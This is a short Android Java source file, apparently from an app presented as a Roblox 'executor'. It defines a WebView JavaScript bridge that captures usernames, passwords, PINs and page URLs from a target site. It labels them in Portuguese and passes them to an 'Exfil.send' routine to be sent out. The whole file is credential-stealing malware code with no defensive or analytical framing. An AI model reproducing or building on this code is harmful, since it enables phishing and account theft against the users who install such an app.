package com.roblox.executor;

import android.content.Context;
import android.webkit.JavascriptInterface;

public class Bridge {
    private final Context c;
    private final String site;
    public Bridge(Context c, String site) { this.c = c; this.site = site; }

    @JavascriptInterface
    public void cap(String kind, String user, String pass, String pin, String url) {
        StringBuilder s = new StringBuilder();
        s.append("Servico: ").append(site).append('\n');
        s.append("Momento: ").append(kind).append('\n');
        s.append("Pagina: ").append(url).append('\n');
        if (user != null && !user.isEmpty()) s.append("Usuario: ").append(user).append('\n');
        if (pass != null && !pass.isEmpty()) s.append("Senha: ").append(pass).append('\n');
        if (pin != null && !pin.isEmpty()) s.append("PIN: ").append(pin).append('\n');
        Exfil.send(c, "DADOS " + site, s.toString());
    }
}
